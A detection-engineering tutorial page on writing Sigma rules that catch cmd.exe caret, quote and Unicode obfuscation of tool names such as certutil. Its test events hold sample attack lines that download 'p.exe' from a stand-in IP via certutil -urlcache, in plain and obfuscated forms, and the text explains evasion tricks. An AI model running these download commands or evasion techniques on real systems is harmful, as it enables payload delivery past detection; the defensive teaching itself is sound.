# Carets and quotes

> Match program names that cmd.exe escapes with carets and quotes, using case-insensitive regular expressions.

Source: https://detection.studio/docs/deeper/obfuscation

If the process tree shows a program running but a search for its name in the parent command line comes up empty, compare the two process events. The shell can change the text before it starts the child.

## Logs to collect

| Log | Written when | Setting |
| --- | --- | --- |
| [Windows process creation](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon#event-id-1-process-creation) | A new process starts, logged as Sysmon event 1, Security event 4688 or both | [Sysmon](https://detection.studio/docs/sources/windows-endpoint) event 1, an EDR sensor, or Security 4688 with [command lines on](https://detection.studio/docs/sources/windows#audit-policy). 4688 has no `OriginalFileName`. |

## Carets and quotes

`cmd.exe` strips its escape character, the caret, before it runs a command, so `c^e^r^t^u^t^i^l` runs `certutil`. That breaks any rule that looks for the plain name in the `cmd.exe` command line. Quotes work too, as `"cer"tutil` finds `certutil.exe`. Carets outside quotes appear in the `cmd.exe` process event and not in the child's, because cmd removes them before it starts the child, so the rule has to look at that event. Quotes inside an argument reach the child's command line, and [command-line matching](https://detection.studio/docs/command-line-matching#recorded-versus-interpreted) shows what each rule makes of them.

> [!FIELD] FireEye, 2018
> Daniel Bohannon's [DOSfuscation write-up](https://cloud.google.com/blog/topics/threat-intelligence/dosfuscation-exploring-obfuscation-and-detection-techniques) observed that attackers add small amounts of obfuscation to payloads that were already detected, to break rigid rules. His Invoke-DOSfuscation framework generates thousands of obfuscated sample commands, which makes it a good source of test events for the rule below.

```sigma live exercise focus="10-11"
title: Cmd starts certutil
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\cmd.exe'
    - OriginalFileName: 'Cmd.Exe'
  selection_cli:
    CommandLine|contains: 'certutil'
  condition: all of selection_*
level: medium
```
```json events
[
  {"_expect": true, "_note": "An attacker runs certutil through cmd to download a payload", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c certutil -urlcache -f http://203.0.113.7/p.exe p.exe"},
  {"_expect": true, "_note": "An attacker breaks up certutil with carets that cmd strips before running", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c c^e^r^t^u^t^i^l -urlcache -f http://203.0.113.7/p.exe p.exe"},
  {"_expect": true, "_note": "An attacker splits certutil with quotes that cmd removes before running", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c \"cer\"tutil -urlcache -f http://203.0.113.7/p.exe p.exe"},
  {"_expect": true, "_note": "An attacker mixes carets, quotes and odd casing to hide certutil from matching", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c C^eR\"tU\"t^iL /urlcache /f http://203.0.113.7/p.exe p.exe"},
  {"_expect": false, "_note": "A user copies a root certificate file to a backup drive with cmd", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c copy C:\\certs\\root.cer D:\\backup\\"}
]
```

None of the three obfuscated commands match. Adding them to the list will not help for long. A caret can go between any two letters, so `certutil` alone has 128 caret patterns before you add quotes. Before reading on, try to replace `contains` with a regular expression that allows any number of carets or quotes between the letters. Use the `re` modifier, and add `|i` for case.

## Regular expressions with `re`

> [!SUCCESS]- Show the answer
> The pattern below reads as the letters of `certutil`, each followed by zero or more carets or quotes. If you leave off `|i`, it misses `C^eR"tU"t^iL`. That's because `re` is the only Sigma match that is case-sensitive by default.

```sigma live targets="splunk,esql,kusto@microsoft_xdr,eql,lucene" focus="10-11"
title: Cmd starts certutil, obfuscated or not
logsource:
  product: windows
  category: process_creation
detection:
  selection_img:
    - Image|endswith: '\cmd.exe'
    - OriginalFileName: 'Cmd.Exe'
  selection_cli:
    CommandLine|re|i: 'c[\^"]*e[\^"]*r[\^"]*t[\^"]*u[\^"]*t[\^"]*i[\^"]*l'
  condition: all of selection_*
level: medium
```
```json events
[
  {"_expect": true, "_note": "An attacker runs certutil through cmd to download a payload", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c certutil -urlcache -f http://203.0.113.7/p.exe p.exe"},
  {"_expect": true, "_note": "An attacker breaks up certutil with carets that cmd strips before running", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c c^e^r^t^u^t^i^l -urlcache -f http://203.0.113.7/p.exe p.exe"},
  {"_expect": true, "_note": "An attacker splits certutil with quotes that cmd removes before running", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c \"cer\"tutil -urlcache -f http://203.0.113.7/p.exe p.exe"},
  {"_expect": true, "_note": "An attacker mixes carets, quotes and odd casing to hide certutil from matching", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c C^eR\"tU\"t^iL /urlcache /f http://203.0.113.7/p.exe p.exe"},
  {"_expect": false, "_note": "A user copies a root certificate file to a backup drive with cmd", "Image": "C:\\Windows\\System32\\cmd.exe", "CommandLine": "cmd.exe /c copy C:\\certs\\root.cer D:\\backup\\"}
]
```

Limit the expensive regular expression check to the events that need it. Keep the `Image` selection alongside the pattern so you only check `cmd.exe` events. Compare how the backends apply the pattern below to judge what the rule will cost to run.

| Backend | Pattern handling | What to watch |
| --- | --- | --- |
| Splunk | A `\| regex` command after the base search | The base search must narrow the events first |
| ES\|QL | `rlike` with `.*(...).*`, and `(?i)` turned into `[cC]` classes | `rlike` must match the whole value |
| Lucene | `/.*(...).*/` on the field | A leading `.*` is one of the slowest Elasticsearch queries |
| EQL | `regex~` | Same leading-wildcard cost as Lucene |
| KQL | `matches regex` with `(?i)` | RE2 has no lookarounds or backreferences |

Whatever your backend, keep to the regular expression subset the [Sigma specification](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-appendix-modifiers.md) allows: classes, alternation, groups, anchors and quantifiers.

## Layers behind the command line

For PowerShell, check whether you already collect the decoded script. With [script block logging](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_logging_windows) enabled, PowerShell writes it to event 4104, where rules such as SigmaHQ's [Suspicious PowerShell Download](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/powershell/powershell_script/posh_ps_susp_download.yml) can match plain text.

Keep the process creation rule as well. Matching obfuscated text gives you a fallback on machines where script block logging was off from the start or an administrator turned it off.

> [!FIELD] Mandiant, 2016
> Matthew Dunwoody's [Greater Visibility Through PowerShell Logging](https://cloud.google.com/blog/topics/threat-intelligence/greater-visibility) pointed out that script block logging records de-obfuscated code as it runs, including commands passed with `-EncodedCommand` and code hidden with XOR or Base64. It is still the cheapest way to see what an encoded command did.

Write a behaviour rule for each risky tool as well, one that ignores how the command was spelled. Beukema's [`analyse_obfuscation`](https://github.com/wietze/windows-command-line-obfuscation) also documents shorthand switches such as `/encod`, quotes inside arguments and invisible Unicode characters, and no modifier covers them all. For `certutil`, SigmaHQ's [Uncommon Network Connection Initiated By Certutil.EXE](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/network_connection/net_connection_win_certutil_initiated_connection.yml) fires on the connection itself.

- [Renamed binaries](https://detection.studio/docs/deeper/renamed): Catch a tool by the name compiled into it.
- [Network egress](https://detection.studio/docs/deeper/egress): System tools that connect to public addresses.

## Hunting tips

Counting obfuscation characters catches carets, `set` substrings and `for` loops in a single rule, whatever name they hide. Red Canary's [Threat Detection Report](https://redcanary.com/threat-detection-report/techniques/windows-command-shell/) takes this approach. Micah Babinski's Sigma port fires when a `cmd.exe` command line holds eight or more of `^ = % ! [ ( ;` or a space, using one anchored `re`. Run it at low severity and raise the count for your fleet, as installers and login scripts pass long `cmd /c` chains full of spaces. It's also a nested-quantifier regex. Keep the `Image` condition next to it.

Unicode lookalikes such as `ˣ` (U+02E3), `―` (U+2015) and the Braille blank (U+2800) break string matches too. SigmaHQ's Unicode rule below matches such characters in `cmd.exe`, PowerShell and script host command lines, and its comments call some of them letters that "get auto-replaced". DEVCORE's [WorstFit research](https://devco.re/blog/2025/01/09/worstfit-unveiling-hidden-transformers-in-windows-ansi/) reports that Windows best-fit conversion, which maps a UTF-16 character missing from the ANSI code page to a similar one, can turn such characters into switches and quotes, and ties it to the PHP-CGI argument injection CVE-2024-4577. Sysmon and 4688 log the Unicode string, so your rule still sees the lookalike even when the program received ASCII.

## Testing the rule

Run this test from PowerShell. A `cmd.exe` prompt would strip the carets before they reach the new process. It prints certutil's help and downloads nothing.

```powershell
cmd.exe /c 'c^ertu^til -?'
```

## Recordings in Labs

| Atomic Red Team test | Rules matched |
| --- | --- |
| [Obfuscated Command in PowerShell](https://detection.studio/labs/replay?test=T1027-7) | 1, up to medium |
| [Obfuscated PowerShell Command via Character Array](https://detection.studio/labs/replay?test=T1027-11), 0:18 video | 1, up to medium |

## Sigma rules on GitHub

| Rule | Repository | Covers |
| --- | --- | --- |
| [Obfuscated Commands - Command Shell](https://github.com/mbabinski/Sigma-Rules/blob/main/2024_RedCanary_ThreatDetectionReport/technique_command_shell_obfuscated_commands.yml) | mbabinski/Sigma-Rules | Eight or more obfuscation characters in a `cmd.exe` command line, from Red Canary's 2024 report (experimental) |
| [Potential CommandLine Obfuscation Using Unicode Characters From Suspicious Image](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_susp_cli_obfuscation_unicode_img.yml) | SigmaHQ/sigma | Lookalike dashes, slashes and blanks in shell and script host command lines |
| [Potential CommandLine Obfuscation Using Unicode Characters](https://github.com/SigmaHQ/sigma/blob/master/rules-threat-hunting/windows/process_creation/proc_creation_win_susp_cli_obfuscation_unicode.yml) | SigmaHQ/sigma | The same characters from any process, for hunting |
| [Powershell Token Obfuscation - Process Creation](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_powershell_token_obfuscation.yml) | SigmaHQ/sigma | Backtick and `-f` format-string tokens from Invoke-Obfuscation, matched with `re` |
| [Potential Commandline Obfuscation Using Escape Characters](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_susp_cli_obfuscation_escape_char.yml) | SigmaHQ/sigma | Only `h^t^t^p` and `h"t"t"p`, a narrow start for the rule on this page |
| [Obfuscated IP Via CLI](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_susp_obfuscated_ip_via_cli.yml) | SigmaHQ/sigma | Hex, octal and percent-encoded IP addresses passed to `ping`, `arp` and URLs |

## References

- [Sigma modifiers](https://sigmahq.io/docs/basics/modifiers.html)
- [Sigma specification: Modifiers](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-appendix-modifiers.md)
- [PowerShell: about_Logging_Windows](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_logging_windows)
- [Mandiant: Greater Visibility Through PowerShell Logging](https://cloud.google.com/blog/topics/threat-intelligence/greater-visibility)
- [Wietze Beukema: Windows command-line obfuscation](https://wietze.github.io/blog/windows-command-line-obfuscation)
- [windows-command-line-obfuscation on GitHub](https://github.com/wietze/windows-command-line-obfuscation)
- [Daniel Bohannon: DOSfuscation](https://cloud.google.com/blog/topics/threat-intelligence/dosfuscation-exploring-obfuscation-and-detection-techniques)
- [SigmaHQ: Potential Dosfuscation Activity](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_cmd_dosfuscation.yml)
- [Red Canary: Windows Command Shell](https://redcanary.com/threat-detection-report/techniques/windows-command-shell/)
- [Red Canary: Obfuscated Files or Information](https://redcanary.com/threat-detection-report/techniques/obfuscated-files-information/)
- [DEVCORE: WorstFit, hidden transformers in Windows ANSI](https://devco.re/blog/2025/01/09/worstfit-unveiling-hidden-transformers-in-windows-ansi/)
- [ATT&CK T1027.010: Command Obfuscation](https://attack.mitre.org/techniques/T1027/010/)
- [Google Cloud: Obfuscated Command Line Detection Using Machine Learning](https://cloud.google.com/blog/topics/threat-intelligence/obfuscated-command-line-detection-using-machine-learning)
